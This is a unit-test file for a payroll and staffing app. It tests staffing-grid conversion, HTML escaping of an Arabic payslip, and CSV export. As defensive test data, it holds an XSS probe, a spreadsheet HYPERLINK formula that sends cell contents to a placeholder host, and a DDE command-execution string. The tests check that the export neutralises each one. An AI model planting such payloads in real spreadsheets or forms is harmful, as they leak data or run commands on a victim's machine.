/** The pure pieces: coverage grid ↔ bands, the printable payslip, report CSV. */
import { describe, expect, it } from "vitest";

import { fromGrid, toGrid } from "./coverage-editor";
import { payslipHtml } from "./payslip-print";
import { toCsv } from "./reports-page";

describe("coverage grid", () => {
  it("spreads bands into hours and merges equal hours back into bands", () => {
    const needs = [
      { day_of_week: 5, band_start: "08:00:00", band_end: "11:00:00", staff: 2, department_id: null },
      { day_of_week: 5, band_start: "11:00:00", band_end: "12:00:00", staff: 3, department_id: null },
      { day_of_week: 6, band_start: "22:00:00", band_end: "23:59:59", staff: 1, department_id: null },
      { day_of_week: 6, band_start: "09:00:00", band_end: "10:00:00", staff: 4, department_id: "kitchen" },
    ];
    const g = toGrid(needs);
    expect(g.get("5|8")).toBe(2);
    expect(g.get("5|10")).toBe(2);
    expect(g.get("5|11")).toBe(3);
    expect(g.get("6|23")).toBe(1);
    // A department's need isn't on the grid.
    expect(g.get("6|9")).toBeUndefined();
    expect(fromGrid(g)).toEqual(needs.slice(0, 3));
  });
});

describe("printable payslip", () => {
  it("is right-to-left in Arabic and escapes what people typed", () => {
    const html = payslipHtml({
      company: "قهوة مدار",
      period: { start_date: "2026-08-26", end_date: "2026-09-25" },
      person: "<script>x</script>",
      lines: [{ label: "الراتب", line: { key: "salary", label: "Salary", amount: 900_000, rule: false } }],
      net: 900_000,
      labels: { title: "قسيمة المرتب", period: "الفترة", employee: "الموظف", net: "الصافي", waived: "اتنازلت عنه" },
      lang: "ar",
      dir: "rtl",
    });
    expect(html).toContain('dir="rtl"');
    expect(html).toContain("@page{size:A4");
    expect(html).not.toContain("<script>");
    expect(html).toContain("&lt;script&gt;");
  });
});

describe("report CSV", () => {
  it("quotes what needs quoting and exports money in pounds", () => {
    const csv = toCsv(
      [
        { id: "n", header: "Name", value: (r: { n: string; p: number }) => r.n },
        { id: "p", header: "Net", value: (r: { n: string; p: number }) => r.p, money: true },
      ],
      [{ n: 'Sara "S", Ahmed', p: 880_050 }],
    );
    expect(csv).toBe('Name,Net\r\n"Sara ""S"", Ahmed",8800.5');
  });

  // Sweep ADMW-W2-8: an expense's "What it's for" is the note a teller typed on
  // the till, and the owner opens this CSV in Excel. Text a spreadsheet would
  // run is written as text (lib/csv's guard), numbers and money stay numbers.
  it("never hands a spreadsheet a formula", () => {
    const cols = [
      { id: "w", header: "What it's for", value: (r: { w: string; a: number; d: number }) => r.w },
      { id: "a", header: "Amount", value: (r: { w: string; a: number; d: number }) => r.a, money: true },
      { id: "d", header: "Days", value: (r: { w: string; a: number; d: number }) => r.d, numeric: true },
    ];
    const csv = toCsv(cols, [
      { w: '=HYPERLINK("https://x.example/?d="&A2,"receipt")', a: -500, d: -5 },
      { w: "@SUM(A1)", a: 1250, d: 2 },
      { w: "+20 100 123 4567", a: 0, d: 0 },
      { w: "-cmd|' /C calc'!A0", a: 0, d: 0 },
    ]);
    const cells = csv.split("\r\n").slice(1).map((l) => l.split(",")[0]);
    expect(cells[0]).toBe('"\'=HYPERLINK(""https://x.example/?d=""&A2')
    expect(csv).toContain("\r\n'@SUM(A1),12.5,2");
    expect(csv).toContain("\r\n+20 100 123 4567,0,0");
    expect(csv).toContain("\r\n'-cmd|' /C calc'!A0,0,0");
    expect(csv).toContain(",-5,-5");
  });
});
